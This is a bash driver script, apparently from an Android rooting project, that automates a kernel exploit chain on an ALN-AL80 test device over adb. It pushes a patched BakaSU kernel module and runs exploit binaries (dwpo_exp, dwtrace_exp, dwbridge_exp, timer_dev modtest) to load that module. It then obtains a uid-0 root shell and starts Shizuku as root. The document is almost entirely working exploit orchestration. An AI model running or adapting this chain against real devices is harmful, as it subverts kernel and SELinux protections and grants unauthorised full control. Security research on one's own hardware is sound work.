#!/bin/bash
# SPDX-License-Identifier: MIT
#
# End-to-end flow on the ALN-AL80 test device:
#   reboot -> DirtyWrap helper tools -> timer_dev modtest (TimerRoot + BakaSU ko)
#         -> BakaSU root shell (uid 0, u:r:shell:s0) -> start Shizuku as root
#
# Prerequisites (see docs/06-reproduce.md):
#   * device files already in /data/local/tmp on the phone:
#       timer_dev, dwpo_exp, dwtrace_exp, dwbridge_exp, reon,
#       kernelsu_modtest.ko   (patched bakasu ko, pushed by this script)
#       ksud_bakasu           (BakaSU libksud.so)
#       libshizuku.so         (extracted lib/arm64/libshizuku.so of Shizuku APK)
#       start_shizuku.sh      (this repo tools/start_shizuku.sh)
#   * host: adb, and $KO set to the patched ko (default: prebuilt in repo? no -
#     build it with tools/patch_bakasu_ko.py, see docs)
#
# Usage:
#   KO=/path/to/bakasu_aln_mgr.ko bash tools/run_flow.sh
#
set -u
SERIAL=${SERIAL:-}          # export SERIAL=<your device serial> (or leave empty for single device)
ADB="adb ${SERIAL:+-s $SERIAL}"
LOG=${LOG:-timer_bk18.log}
KO=${KO:-}            # patched BakaSU ko (--preflight --manager-stub)

if [ -z "$KO" ] || [ ! -f "$KO" ]; then
  echo "KO=<patched bakasu ko> required" >&2
  exit 1
fi

echo "[*] reboot"
$ADB reboot
sleep 8
for i in $(seq 1 60); do
  st=$(timeout 6 $ADB get-state 2>/dev/null)
  if [ "$st" = "device" ]; then
    bc=$(timeout 6 $ADB shell getprop sys.boot_completed 2>/dev/null | tr -d '\r')
    [ "$bc" = "1" ] && break
  fi
  sleep 3
done
sleep 12

echo "[*] push ko + prepare trace"
$ADB push "$KO" /data/local/tmp/kernelsu_modtest.ko >/dev/null
$ADB shell "sync; md5sum /data/local/tmp/kernelsu_modtest.ko;
  echo 65536 > /sys/kernel/tracing/buffer_size_kb;
  echo 1 > /sys/kernel/tracing/tracing_on; echo > /sys/kernel/tracing/trace;
  cd /data/local/tmp && ./dwpo_exp >/dev/null 2>&1; ./dwtrace_exp >/dev/null 2>&1;
  ./dwbridge_exp >/dev/null 2>&1; echo prep_done"

echo "[*] run timer_dev modtest"
$ADB shell "cd /data/local/tmp; rm -f $LOG;
  (setsid ./reon 1500 >/dev/null 2>&1 &); sleep 1;
  (setsid ./timer_dev modtest > $LOG 2>&1 &); echo started"
for i in $(seq 1 110); do
  sleep 2
  out=$(timeout 5 $ADB shell "cd /data/local/tmp; grep -c 'MODULE LOADED' $LOG 2>/dev/null;
    grep -c 'abort this boot' $LOG 2>/dev/null; grep -c 'orchestrate done' $LOG 2>/dev/null" 2>/dev/null | tr '\n' ' ')
  echo "[$i] $out"
  case "$out" in *"1 0 0"*|*"0 0 1"*|*"1 0 1"*) echo DETECT; break;; esac
done

echo "[*] verify BakaSU su"
$ADB shell 'printf "id; cat /proc/self/attr/current\nexit\n" | /data/local/tmp/ksud_bakasu debug su 2>&1 | tail -4'

echo "[*] start Shizuku as root"
$ADB shell 'touch /data/local/tmp/shizuku.log; chmod 666 /data/local/tmp/shizuku.log'
$ADB shell 'printf "sh /data/local/tmp/start_shizuku.sh\nexit\n" | /data/local/tmp/ksud_bakasu debug su 2>&1 | tail -20'

echo "[*] verify shizuku_server"
$ADB shell 'p=$(pidof shizuku_server); echo pid=$p; [ -n "$p" ] && grep -E "^Uid|^Gid|^Seccomp|^CapEff" /proc/$p/status; [ -n "$p" ] && cat /proc/$p/attr/current'

echo "[*] pull log"
$ADB pull "/data/local/tmp/$LOG" "./$LOG" 2>&1 | tail -1
